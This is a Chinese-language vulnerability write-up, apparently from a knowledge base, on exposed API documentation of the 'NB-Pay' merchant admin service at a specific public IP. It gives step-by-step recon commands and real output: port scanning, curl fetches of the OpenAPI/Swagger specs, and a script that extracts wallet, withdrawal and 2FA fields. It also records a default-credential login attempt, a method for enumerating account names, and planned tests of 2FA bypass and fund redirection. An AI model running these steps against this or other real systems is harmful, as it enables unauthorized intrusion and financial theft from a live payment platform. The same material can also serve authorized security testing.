# NB-Pay「商户后台服务端」(:8892 /merchant-admin) 文档面未鉴权暴露

## 0. 结论
同主机 `34.92.225.127` 的 `8892` 端口独立运行 NB-Pay「商户后台服务端」（Spring Boot），
context path `/merchant-admin`。文档面零认证可读：

- OpenAPI 3.0.3：`/merchant-admin/v3/api-docs` → 200 / 136,835 B，paths **119**、components.schemas **134**
- Swagger 2.0：`/merchant-admin/v2/api-docs` → 200 / 158,898 B
- knife4j 在线调试台：`/merchant-admin/doc.html` → 200 / 1,766 B
- 资源清单：`/merchant-admin/swagger-resources` → 200 `[{"url":"/v2/api-docs"}]`

泄露的是商户后台的完整接口地图：商户管理、提现审核、转账/代付、收款方式、钱包流水、
白名单、角色权限、登录认证等接口的路径、方法、必填参数与返回字段结构，
其中 `walletAddress`、`googleSecret`、`paymentPassword`、`withdrawAmount`、`handlingFee`
等资金/2FA 字段可直接转成定向测试点。

**边界**：同一 app 的业务接口统一返回 `code:4000`（登录过期），唯文档面未鉴权。
因此定性为「未鉴权暴露完整接口地图（暴露面）」而不是「后台已被非预期访问」，severity=medium。

## 1. 前置条件
- `8892/tcp` 公网可达；裸 IP + 端口直连即可，无需 Host 头 / SNI / 证书。
- 零凭据：不需要 Cookie / Token / Authorization / 签名头。
- 执行机有系统代理时必须 `curl --noproxy '*'`，否则代理页/挑战页会造出假 200、假 JSON。

## 2. 端口与 context path 发现
```bash
nmap -n -Pn -p- --min-rate 2000 <IP>
```
同主机实测五套独立文档面/服务，逐个端口、逐个前缀验，别以偏概全：

| 端口 | context path | 角色 | 规模 | 关联条目 |
|---|---|---|---|---|
| 8892 | `/merchant-admin` | 商户后台服务端（本条目） | 119 path / 134 schema | — |
| 8891 | `/new-pay-admin` | 支付总后台 | 301 path / 290 schema | KB#39522 |
| 8771 | `/web-site-admin` | 官网管理后台 | 115 path | KB#39493 |
| 8893 | `/` | 商户上分/下分回调 API | 4 path | KB#39514 |
| 8890 | `/new-pay-app` | 支付APP服务端 | 92 path / 290 schema | KB#39580 |

另一条入口来源：主站前端 bundle 里 grep 硬编码的后端地址与端口。

## 3. 文档四连（判据四项：status + size + content-type + json 可解析）
```bash
B=http://<IP>:8892/merchant-admin

curl -sS --noproxy '*' -o oa.json -w '%{http_code} %{size_download} %{content_type}\n' $B/v3/api-docs
curl -sS --noproxy '*' -o s2.json -w '%{http_code} %{size_download}\n' $B/v2/api-docs
curl -sS --noproxy '*' -o /dev/null -w '%{http_code}\n' $B/doc.html
curl -sS --noproxy '*' $B/swagger-resources
```
实测回显：
```
200 136835 application/json      # v3/api-docs
200 158898                       # v2/api-docs
200                              # doc.html (knife4j UI)
200 [{"url":"/v2/api-docs"}]     # swagger-resources
```
规模判定（不要只数文件体积）：
```bash
python3 -c "import json;d=json.load(open('oa.json'));print(d['info']['title'],len(d['paths']),len(d['components']['schemas']))"
# 商户后台服务端 119 134
```
`oa.json` 头部：`{"openapi":"3.0.3","info":{"title":"商户后台服务端",...},"paths":{...119...},"components":{"schemas":{...134...}}}`
`s2.json` 头部：`{"swagger":"2.0",...}`

## 4. 抽资金 / 2FA 类接口与字段
```bash
python3 - <<'EOF'
import json, re
d = json.load(open('oa.json'))
kw = re.compile(r'wallet|withdraw|transfer|payment|merchant|white|role|login|audit|review|fee', re.I)
for p, v in d['paths'].items():
    if kw.search(p):
        print([m.upper() for m in v], p)
EOF
```
`components.schemas` 中可见的敏感字段（示例）：
`walletAddress`、`googleSecret`、`paymentPassword`、`withdrawAmount`、`handlingFee`、
以及收款方式/钱包流水/白名单/角色权限相关模型。

对应可测点：
1) `walletAddress` / `merchantWalletAddress` / `receiverWalletAddress` 在请求侧是否可改写 → 资金改向；
2) `googleSecret` / `paymentPassword` 是否可预置或覆写 → 2FA / 支付密码绕过；
3) `withdrawAmount` / `handlingFee` / `handlingFeeRatio` 是否调用侧可控 → 提现篡改；
4) 白名单与角色权限接口的字段 → 垂直访问控制验证的输入集。

## 5. 业务层鉴权对照（关键，避免夸大）
```bash
curl -sS --noproxy '*' -X POST -H 'Content-Type: application/json' \
  -d '{"pageNum":1,"pageSize":10,"userId":"1","walletId":"1"}' \
  $B/api/user/v1/list
```
```json
{"code":4000,"msg":"当前登录过期，请重新登录！","data":null}
```
20 个接口零凭据单发（间隔 ≥2s）全部 code:4000，含：
`/api/user/v1/list`、`/api/role/v1/list`、`/api/recharge/v1/list`、`/api/withdraw/v1/list`、
`/api/wallet-turnover/v1/list`、`/api/payment/v1/list`、`/api/base/v1/payment-list`、
`/api/base/v1/handling-fee`、`/api/whitelist/v1/list`、`/api/base/v1/upload-file`。
⇒ 业务接口鉴权有效，仅文档面未鉴权。结论写「未鉴权暴露完整接口地图，为非预期调用/验签绕过提供暴露面」。

## 6. 账号存在性预言（顺手零成本）
```bash
curl -sS --noproxy '*' -X POST -H 'Content-Type: application/json' \
  -d '{"loginAccount":"admin","passWord":"123456","verificationCode":"123456"}' \
  $B/api/login/v1/login
```
```json
{"code":4001,"msg":"账号输入有误，用户不存在！","data":null}
```
`4001` = 用户不存在，与「密码错误」文案可区分 ⇒ 可匿名批量枚举商户/管理员账号名。
本实例 `admin/123456` 未命中，未取得会话（弱口令验证结论需另立条目并留证）。

## 7. actuator 探测（别漏也别夸大）
`/merchant-admin/actuator`、`/actuator/env`、`/actuator/heapexport` 实测均 JSON 404，
context 内无 actuator，未泄露配置与堆转储 —— 不要往「配置泄露」方向硬写。

## 8. 判据与坑
- 判据四项：HTTP 200 + 合理体积（几十~几百 KB）+ `application/json` + `json.loads` 成功且含 `openapi`/`swagger` 键。
  只看 200 会被 SPA fallback 与代理页骗。
- 404 时依次换路径：`/merchant-admin/v3/api-docs`、`/merchant-admin/v2/api-docs`、
  `/merchant-admin/swagger-resources`、`/merchant-admin/doc.html`、`/merchant-admin/swagger-ui/index.html`。
  漏掉 context path 是最常见的假阴性。
- 端口不固定：换实例先全端口扫描，别假设 8892。
- 同主机多套服务各自有文档面（8890 / 8891 / 8771 / 8893），发现一个端口不等于覆盖全部。
- 登录接口带 `verificationCode` 字段不代表服务端真校验；但也别把 4001 用户名不存在误读成验证码通过。

## 9. 后续方向（需授权，涉及资金须限流 + 回滚 + 单独留证）
1) 以文档必填参数为输入集，逐条做垂直/水平访问控制验证（是否只认会话不校验角色）；
2) `googleSecret` / `paymentPassword` 请求侧可写性 → 2FA 绕过；
3) `walletAddress` / `withdrawAmount` / `handlingFee` 调用侧可写性 → 资金改向/提现篡改（C:H/I:H）；
4) 结合 4001 / 密码错误的文案差异做账号枚举，再定向弱口令验证。